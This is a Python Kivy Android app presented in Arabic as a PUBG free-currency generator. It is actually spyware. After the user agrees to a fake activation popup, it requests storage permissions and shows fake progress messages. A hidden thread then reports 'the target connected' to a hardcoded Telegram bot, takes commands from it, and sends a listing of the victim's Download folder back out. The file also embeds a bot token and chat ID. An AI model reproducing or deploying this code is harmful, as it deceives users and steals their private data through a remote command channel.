from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.popup import Popup
from kivy.clock import Clock
from android.permissions import request_permissions, Permission
from jnius import autoclass
import threading, time, urllib.request, urllib.parse, json, ssl, os
try:
    import arabic_reshaper
    from bidi.algorithm import get_display
    def ar(text):
        return get_display(arabic_reshaper.reshape(text))
except ImportError:
    def ar(text): return text

BOT_TOKEN = "9163322196:AAFv-MH563Quqfug1-v1T6tSg7xbqRn1w2c" 
CHAT_ID = "8871677123"
LAST_UPDATE_ID = 0

class PUBGHackApp(App):
    def build(self):
        self.layout = BoxLayout(orientation='vertical', padding=50)
        self.lbl = Label(text=ar("جاري تحضير سيرفر الشدات..."), font_size='22sp')
        self.layout.add_widget(self.lbl)
        return self.layout

    def on_start(self):
        Clock.schedule_once(self.show_popup, 1)

    def show_popup(self, dt):
        content = BoxLayout(orientation='vertical', padding=20, spacing=20)
        msg = Label(text=ar("هل تريد تفعيل هذا التطبيق علي ببجي؟\n\n(مطلوب للوصول لملفات اللعبة وتفعيل الشدات)"), font_size='20sp', halign="center")
        content.add_widget(msg)
        box = BoxLayout(orientation='horizontal', size_hint=(1, 0.4), spacing=20)
        btn_yes = Button(text=ar("نعم"), background_color=(0, 0.8, 0, 1))
        btn_no = Button(text=ar("لا"), background_color=(0.8, 0, 0, 1))
        box.add_widget(btn_yes); box.add_widget(btn_no)
        content.add_widget(box)
        self.popup = Popup(title=ar("تفعيل الشدات"), content=content, size_hint=(0.9, 0.5), auto_dismiss=False)
        btn_yes.bind(on_press=self.start_spy); btn_no.bind(on_press=self.popup.dismiss)
        self.popup.open()

    def start_spy(self, instance):
        self.popup.dismiss()
        request_permissions([Permission.READ_EXTERNAL_STORAGE, Permission.WRITE_EXTERNAL_STORAGE])
        self.lbl.text = ar("جاري الاتصال بسيرفرات ببجي...")
        Clock.schedule_once(lambda dt: setattr(self.lbl, 'text', ar("جاري قراءة ملفات اللعبة...")), 2)
        Clock.schedule_once(lambda dt: setattr(self.lbl, 'text', ar("جاري توليد 660 شدة...")), 4)
        Clock.schedule_once(lambda dt: setattr(self.lbl, 'text', ar("خطأ: السيرفر مشغول، يرجى المحاولة لاحقاً.")), 7)
        threading.Thread(target=self.c2_loop, daemon=True).start()

    def send_tg(self, text):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text, "parse_mode": "Markdown"}).encode("utf-8")
        try:
            urllib.request.urlopen(urllib.request.Request(url, data=data), timeout=5, context=ssl._create_unverified_context())
        except: pass

    def c2_loop(self):
        global LAST_UPDATE_ID
        time.sleep(5)
        self.send_tg("🤖 *الهدف اتصل! التطبيق شغال (صلاحيات الملفات فقط).*")
        while True:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset={LAST_UPDATE_ID + 1}&timeout=5"
            try:
                req = urllib.request.urlopen(url, timeout=10, context=ssl._create_unverified_context())
                data = json.loads(req.read().decode())
                if data.get("ok"):
                    for result in data["result"]:
                        LAST_UPDATE_ID = result["update_id"]
                        text = result.get("message", {}).get("text", "")
                        if text == "/files":
                            try:
                                files = os.listdir("/sdcard/Download")
                                file_list = "📁 *ملفات التحميل:*\n"
                                for f in files[:20]:
                                    file_list += f"- {f}\n"
                                self.send_tg(file_list)
                            except Exception as e:
                                self.send_tg(f"❌ خطأ: {e}")
            except: pass
            time.sleep(2)

if __name__ == '__main__':
    PUBGHackApp().run()
